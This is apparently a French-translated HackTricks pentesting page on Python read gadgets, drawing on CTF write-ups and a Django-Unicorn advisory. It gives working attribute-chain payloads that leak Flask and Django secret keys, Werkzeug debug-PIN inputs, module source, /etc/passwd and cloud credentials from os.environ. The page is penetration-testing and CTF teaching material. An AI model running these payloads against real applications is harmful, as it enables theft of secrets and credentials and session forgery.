# <span class="translation-source-anchor" id="python-internal-read-gadgets"></span>Gadgets de lecture internes de Python

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Informations de base

Différentes vulnérabilités, comme les [**chaînes de format Python**](bypass-python-sandboxes/index.html#python-format-string) ou la [**pollution de classes**](class-pollution-pythons-prototype-pollution.md), peuvent vous permettre de **lire des données internes de Python, mais pas d’exécuter du code**. Un testeur d’intrusion devra donc tirer le meilleur parti de ces permissions de lecture pour **obtenir des privilèges sensibles et faire évoluer la vulnérabilité**.

### <span class="translation-source-anchor" id="flask---read-secret-key"></span>Flask – Lire la clé secrète

La page principale d’une application Flask contient probablement l’objet global **`app`** , où ce **secret est configuré**.

```python
app = Flask(__name__, template_folder='templates')
app.secret_key = '(:secret:)'
```

Dans ce cas, il est possible d’accéder à cet objet en utilisant simplement n’importe quel gadget permettant d’**accéder aux objets globaux** depuis la [**page sur le contournement des environnements sandbox Python**](bypass-python-sandboxes/index.html).

Dans le cas où **la vulnérabilité se trouve dans un autre fichier Python**, vous avez besoin d’un gadget permettant de parcourir les fichiers jusqu’au fichier principal afin d’**accéder à l’objet global `app.secret_key`** et de pouvoir [**élever vos privilèges** en connaissant cette clé](../../network-services-pentesting/pentesting-web/flask.md#flask-unsign).

Un payload comme celui-ci, [tiré de ce write-up](https://ctftime.org/writeup/36082) :<sup>[[3]](#references)</sup>

```python
__init__.__globals__.__loader__.__init__.__globals__.sys.modules.__main__.app.secret_key
```

Utilisez ce payload pour **lire `app.secret_key`**. Si la faille d’origine permet également une primitive d’écriture (par exemple, une pollution de classes), le même chemin peut servir à la remplacer et à signer des cookies Flask plus privilégiés.

### <span class="translation-source-anchor" id="werkzeug---machine_id-and-node-uuid"></span>Werkzeug – machine_id et UUID du nœud

[**En utilisant ces payloads tirés de ce write-up**](https://vozec.fr/writeups/tweedle-dum-dee/), vous pourrez accéder à **machine_id** et à l’**UUID** du nœud, qui sont les **éléments privés** nécessaires pour [**générer le code PIN de Werkzeug**](../../network-services-pentesting/pentesting-web/werkzeug.md) et accéder à la console Python dans `/console` si le **mode débogage est activé** :<sup>[[4]](#references)</sup>

```python
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug]._machine_id}
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug].uuid._node}
```

> [!WARNING]
> Notez que vous pouvez obtenir le **chemin local du serveur vers `app.py`** en générant une **erreur** sur la page Web, ce qui vous **révélera le chemin**.

Si la vulnérabilité se trouve dans un autre fichier Python, consultez l’astuce Flask précédente pour accéder aux objets du fichier Python principal.

### <span class="translation-source-anchor" id="django---secret_key-and-settings-module"></span>Django – SECRET_KEY et module de paramètres

L’objet de configuration Django est mis en cache dans `sys.modules` au démarrage de l’application. Avec uniquement des primitives de lecture, vous pouvez divulguer **`SECRET_KEY`**, les clés de secours, les identifiants de base de données ou les sels de signature :

```python
# When DJANGO_SETTINGS_MODULE is set (usual case)
sys.modules[os.environ['DJANGO_SETTINGS_MODULE']].SECRET_KEY

# Through the global settings proxy
a = sys.modules['django.conf'].settings
(a.SECRET_KEY, a.SECRET_KEY_FALLBACKS, a.DATABASES, a.SIGNING_BACKEND,
 a.SESSION_ENGINE, a.SESSION_SERIALIZER)
```

Si le gadget vulnérable se trouve dans un autre module, parcourez d’abord les variables globales :

```python
__init__.__globals__['sys'].modules['django.conf'].settings.SECRET_KEY
```

`SECRET_KEY_FALLBACKS` sont tout aussi précieuses que la `SECRET_KEY` actuelle : elles continuent de valider les anciennes valeurs signées pendant la rotation.<sup>[[1]](#references)</sup> Divulguez également `SESSION_ENGINE` et `SESSION_SERIALIZER` pour déterminer rapidement si l’impact se limite à la falsification de cookies ou s’il est plus important. Pour connaître les détails de l’impact Web, consultez la [**page de test d’intrusion Django**](../../network-services-pentesting/pentesting-web/django.md).

### <span class="translation-source-anchor" id="module-loader-gadgets---read-source-code-and-files"></span>Gadgets de chargement de modules – lire le code source et les fichiers

Les modules Python chargés conservent généralement un `__loader__`. Les chargeurs basés sur des fichiers exposent souvent `get_source()` et `get_data()`, qui sont des **primitives en lecture seule** idéales lorsque vous pouvez déjà accéder à un objet module, mais pas à `open()` :

```python
m = __init__.__globals__['sys'].modules['__main__']
m.__loader__.get_source(m.__name__)   # source of app.py / __main__
m.__loader__.get_data(m.__file__)     # raw bytes of the same file
```

Cela est très utile pour extraire des **modules de configuration, des blueprints, des fichiers auxiliaires ou des routes cachées** et récupérer des clés d’API, des DSN, des chemins de flags ou des points d’entrée de gadgets supplémentaires.

Si vous ne disposez que de l’énumération des sous-classes, recherchez le chargeur par son nom au lieu de coder en dur un index :

```python
# unbound call: first argument acts as a dummy self
[c for c in object.__subclasses__() if c.__name__ == 'FileLoader'][0].get_data('.', '/etc/passwd')
```

### <span class="translation-source-anchor" id="generator--coroutine-frame-globals"></span>Variables globales des frames de générateurs et de coroutines

Si vous pouvez créer ou atteindre un objet générateur ou coroutine, sa frame peut divulguer les variables globales **sans nécessiter de gadget de fonction `__globals__`**. C’est utile contre les filtres qui bloquent uniquement les noms dunder et oublient les attributs de frame tels que `gi_frame`, `ag_frame`, `cr_frame` ou `f_globals` :

```python
(_ for _ in ()).gi_frame.f_globals['__builtins__']
(_ for _ in ()).gi_frame.f_globals['sys'].modules['os'].environ
```

Une fois les variables globales de la frame obtenues, poursuivez exactement comme avec les autres gadgets (`sys.modules`, objets de paramètres, `os.environ`, etc.). Les contournements récents de sandbox redécouvrent sans cesse cette méthode, car `gi_frame` et `f_globals` ne sont pas des attributs dunder et échappent souvent aux listes de refus naïves.

### <span class="translation-source-anchor" id="environment-variables--cloud-creds-via-loaded-modules"></span>Variables d’environnement et identifiants cloud via les modules chargés

De nombreux environnements de jail importent encore `os` ou `sys` quelque part. Vous pouvez détourner n’importe quelle fonction accessible avec `__init__.__globals__` pour accéder au module `os` déjà importé et extraire les **variables d’environnement** contenant des jetons d’API, des clés cloud ou des flags :

```python
# Classic os._wrap_close subclass index may change per version
cls = [c for c in object.__subclasses__() if 'os._wrap_close' in str(c)][0]
cls.__init__.__globals__['os'].environ['AWS_SECRET_ACCESS_KEY']
```

Si l’index des sous-classes est filtré, utilisez les chargeurs :

```python
__loader__.__init__.__globals__['sys'].modules['os'].environ['FLAG']
```

Les variables d’environnement sont souvent les seuls secrets nécessaires pour passer de la lecture à une compromission complète (clés IAM cloud, URL de bases de données, clés de signature, etc.).

### <span class="translation-source-anchor" id="django-unicorn-class-pollution-cve-2025-24370"></span>Pollution de classe dans Django-Unicorn (CVE-2025-24370)

`django-unicorn` ([**GHSA-g9wf-5777-gq43**](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43), versions affectées `<0.61.0`) permettait la **pollution de classe** au moyen de requêtes de composant forgées. Un chemin de propriété tel que `__init__.__globals__` pouvait atteindre les variables globales du module du composant et les modules importés ; l’avis démontre la modification de `SECRET_KEY` de Django et de valeurs dans `os.environ`, plutôt qu’un exploit en lecture seule.<sup>[[5]](#references)</sup> Si une faille distincte permet d’accéder en lecture au même graphe d’objets, ces variables globales peuvent exposer la configuration et les identifiants sans nécessiter l’exécution de code.

### <span class="translation-source-anchor" id="gadget-collections-for-chaining"></span>Collections de gadgets pour le chaînage

Des CTF récents et des recherches sur les pyjails montrent des chaînes de lecture fiables, construites uniquement avec l’accès aux attributs et l’énumération des sous-classes. Des listes entretenues par la communauté, comme [**pyjailbreaker**](https://github.com/jailctf/pyjailbreaker), répertorient des centaines de gadgets minimaux que vous pouvez combiner pour passer des objets à `__globals__`, à `sys.modules`, puis aux données sensibles.<sup>[[2]](#references)</sup> Privilégiez les **recherches par attribut ou par nom** plutôt que les index bruts des sous-classes, car la position de `os._wrap_close`, `FileLoader`, `warnings.catch_warnings`, etc. varie selon les versions de Python et les bibliothèques supplémentaires importées.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Documentation de Django sur la signature cryptographique](https://docs.djangoproject.com/en/6.0/topics/signing/)
- [2] [pyjailbreaker – Wiki des gadgets de sandbox Python](https://github.com/jailctf/pyjailbreaker)
- [3] [CTFtime.org / idekCTF 2022 / task manager / solution détaillée](https://ctftime.org/writeup/36082)
- [4] [Tweedle Dum & Dee – solution détaillée du FCSC 2023](https://vozec.fr/writeups/tweedle-dum-dee/)
- [5] [Vulnérabilité de pollution de classe dans Django-Unicorn, menant à une exécution de code à distance (RCE), une XSS, un DoS et un contournement de l’authentification (GHSA-g9wf-5777-gq43)](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43)

{{#include ../../banners/hacktricks-training.md}}
